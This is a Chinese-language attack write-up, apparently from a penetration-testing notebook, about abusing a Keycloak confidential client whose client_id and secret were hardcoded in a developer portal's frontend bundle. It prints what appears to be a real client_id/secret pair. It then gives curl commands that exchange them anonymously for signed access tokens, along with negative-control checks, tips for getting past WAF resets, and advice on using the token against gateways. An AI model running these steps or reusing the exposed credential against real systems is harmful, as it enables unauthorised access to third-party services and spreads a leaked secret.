# Keycloak realm=externo：前端硬编码 client 凭据 → 匿名 client_credentials 签发 access_token

## 本质
开发者门户 SPA 的构建产物里内联了一个 confidential client 的 client_id / client_secret
（portal_developer_web / OCq99Ukty16wzk8RiMYksuBmTUoYIwNo）。Keycloak 的 realm=externo
声明支持 client_credentials，且该 client 未被限制使用方 → 任何匿名者拿这两个值走 Basic
认证即可换出真实 RSA 签名的 access_token（带 refresh_token）。

属于「机密客户端凭据随前端下发」的典型问题：密钥本意只给自家 BFF/网关头用，
一旦进 bundle 就等于公开，且未绑定 IP/Origin、未关闭 client_credentials。

## 前置
- 443 可达 IdP 主机、realm 名已知（本例从门户 bundle 的 OIDC 配置 / 登录跳转 URL 提取）；
- 从门户前端 bundle（main-*.js、<n>.dec.js 等分块）grep RHSSO_CLIENT_ID / CLIENT_SECRET
  一类键名现拉现取（构建 hash 会变，别照抄旧值）；
- 无需任何用户账号或会话。

## 1) 确认 realm 存活且声明 client_credentials
```bash
curl -sk --noproxy '*' 'https://<AUTH_HOST>/auth/realms/<realm>/.well-known/openid-configuration'
```
判据：200 + JSON 含 `"grant_types_supported":["authorization_code","client_credentials",...]`
与 token_endpoint。若裸 /auth 被边缘设备重置，直接打完整 realm 路径。

## 2) 匿名换 token（主证据）
```bash
curl -sk --noproxy '*' -i -X POST \
  'https://<AUTH_HOST>/auth/realms/<realm>/protocol/openid-connect/token' \
  -u '<CLIENT_ID>:<CLIENT_SECRET>' \
  -d 'grant_type=client_credentials'
```
```http
HTTP/1.1 200 OK
Content-Type: application/json

{"access_token":"eyJhbGciOiJSUzI1NiIsInR5cCI6IkpXVCJ9...",
 "expires_in":300,"refresh_token":"...","token_type":"Bearer"}
```
判据：200 + 三段式 RS256 JWT。解 payload 应见 `"azp":"<CLIENT_ID>"`、`"typ":"Bearer"`、
空 scope 的服务账号身份 ⇒ 该凭据是有效且被接受的（不是端点对任意值放行）。

## 3) 负控（必做）
- 同一请求换假 secret → 401 `{"error":"invalid_client"}`；
- 去掉 -u → 401；
- 把 client_id 换成另一个 realm 的 client 名打同一 realm → `invalid_client`
  （证凭据是必要条件，不是端点宽松）。

## 失败常见原因
- 404：realm 名错或客户端打到了别的 realm；从 bundle/登录跳转里重新取准确 realm。
- 000/连接重置：裸 /auth 被 WAF 丢弃，加 --http1.1 或直连完整 realm 路径，并 --noproxy '*'。
- 401 invalid_client：值过期（前端已轮换）→ 重拉最新 bundle；或该 client 已改为 public。
- 401 unauthorized_client：该 client 在别的 realm 下且未开 client_credentials，换 realm。
- 403 userinfo：正常——这是空 scope 的服务账号 token，userinfo 不适用。

## 影响与边界
- 可用于任何信任该 realm 的 RS256 验签资源（网关只看签名与 azp 时即成通行证）；
- 但空 scope 服务账号 token 不携带业务用户身份，打业务接口时仍可能被 claims 校验
  （例如需要 cooperado 元数据）挡住——先拿它当授权门凭证，再做参数级验证；
- 同一套前端凭据往往还能以请求头形式直通其它网关（见同族条目），token 只是其中一种用法。